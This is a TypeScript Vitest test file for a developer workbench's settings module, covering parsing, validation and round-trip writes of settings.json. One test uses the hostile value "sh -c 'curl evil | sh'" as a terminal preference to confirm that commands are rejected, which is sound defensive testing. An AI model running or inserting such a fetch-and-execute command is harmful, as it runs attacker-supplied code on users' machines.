import fs from "fs";
import os from "os";
import path from "path";
import { afterAll, beforeEach, describe, expect, it, vi } from "vitest";

const root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "workbench-settings-")));
const dataDir = path.join(root, "data");
const file = path.join(dataDir, "settings.json");

async function load() {
  vi.resetModules();
  return import("./settings");
}

beforeEach(() => {
  vi.stubEnv("WORKBENCH_DATA_DIR", dataDir);
  fs.rmSync(dataDir, { recursive: true, force: true });
});

afterAll(() => {
  fs.rmSync(root, { recursive: true, force: true });
});

const save = (data: unknown) => {
  fs.mkdirSync(dataDir, { recursive: true });
  fs.writeFileSync(file, typeof data === "string" ? data : JSON.stringify(data));
};

describe("readSettings", () => {
  it("returns empty settings when there's no file (and creates the data folder)", async () => {
    const { readSettings } = await load();
    expect(readSettings()).toEqual({ hiddenProjects: [], parked: {} });
    expect(fs.existsSync(dataDir)).toBe(true);
  });

  it("returns empty settings for a corrupt file", async () => {
    save("{ not json");
    const { readSettings } = await load();
    expect(readSettings()).toEqual({ hiddenProjects: [], parked: {} });
  });

  it("keeps only well-formed values", async () => {
    save({
      hiddenProjects: ["alpha", 3, null, "beta"],
      parked: { alpha: "ci:CI failing", beta: 5 },
      projectsDir: "relative/path",
      setupCompletedAt: 123,
      extra: true,
    });
    const { readSettings } = await load();
    expect(readSettings()).toEqual({ hiddenProjects: ["alpha", "beta"], parked: { alpha: "ci:CI failing" } });
  });

  it("keeps recently opened projects that are well formed, newest first, each once, at most 10", async () => {
    const at = (min: number) => new Date(Date.UTC(2026, 10, 28, 12, min)).toISOString();
    save({
      recentProjects: [
        { name: "old", at: at(1) },
        { name: "new", at: at(30) },
        { name: "new", at: at(2) },
        { name: "", at: at(3) },
        { name: "__proto__", at: at(4) },
        { name: "bad-time", at: "yesterday" },
        "junk",
        ...Array.from({ length: 12 }, (_, i) => ({ name: `p${i}`, at: at(5 + i) })),
      ],
    });
    const { readSettings } = await load();
    const names = readSettings().recentProjects!.map((r) => r.name);
    expect(names[0]).toBe("new");
    expect(names).toHaveLength(10);
    expect(names).not.toContain("old");
    expect(names.filter((n) => n === "new")).toHaveLength(1);
  });

  it("puts a project just opened first", async () => {
    const { withRecent } = await load();
    const list = [
      { name: "a", at: "2026-11-28T10:00:00.000Z" },
      { name: "b", at: "2026-11-28T09:00:00.000Z" },
    ];
    expect(withRecent(list, "b", "2026-11-28T11:00:00.000Z").map((r) => r.name)).toEqual(["b", "a"]);
  });

  it("reads the projects folder and setup time", async () => {
    save({ projectsDir: "/Users/me/code", setupCompletedAt: "2026-11-09T00:00:00.000Z" });
    const { readSettings } = await load();
    expect(readSettings()).toMatchObject({ projectsDir: "/Users/me/code", setupCompletedAt: "2026-11-09T00:00:00.000Z" });
  });

  it("treats a non-object as empty", async () => {
    save("null");
    const { readSettings } = await load();
    expect(readSettings()).toEqual({ hiddenProjects: [], parked: {} });
  });

  it("reads preferences as ids from the fixed lists", async () => {
    save({ preferences: { editor: "cursor", terminal: "iterm2", rescan: "5m" } });
    const { readSettings } = await load();
    expect(readSettings().preferences).toEqual({ editor: "cursor", terminal: "iterm2", rescan: "5m" });
  });

  it("drops preferences that aren't known ids: never a path or a command", async () => {
    save({
      preferences: { editor: "/Applications/Calculator.app", terminal: "sh -c 'curl evil | sh'", rescan: "5m", shell: "/bin/sh" },
    });
    const { readSettings } = await load();
    expect(readSettings().preferences).toEqual({ rescan: "5m" });
  });

  it.each([{ editor: 1 }, "vscode", [], null])("leaves preferences out when none are usable (%j)", async (preferences) => {
    save({ preferences });
    const { readSettings } = await load();
    expect(readSettings()).toEqual({ hiddenProjects: [], parked: {} });
  });
});

describe("writeSettings", () => {
  it("writes settings that read back the same", async () => {
    const { readSettings, writeSettings } = await load();
    const data = { hiddenProjects: ["alpha"], parked: { beta: "behind:2 behind" }, projectsDir: "/Users/me/code" };
    writeSettings(data);
    expect(JSON.parse(fs.readFileSync(file, "utf-8"))).toEqual(data);
    expect(readSettings()).toEqual(data);
  });

  it("recreates the data folder if it was removed", async () => {
    const { writeSettings } = await load();
    writeSettings({ hiddenProjects: [], parked: {} });
    fs.rmSync(dataDir, { recursive: true });
    writeSettings({ hiddenProjects: ["x"], parked: {} });
    expect(fs.existsSync(file)).toBe(true);
  });
});
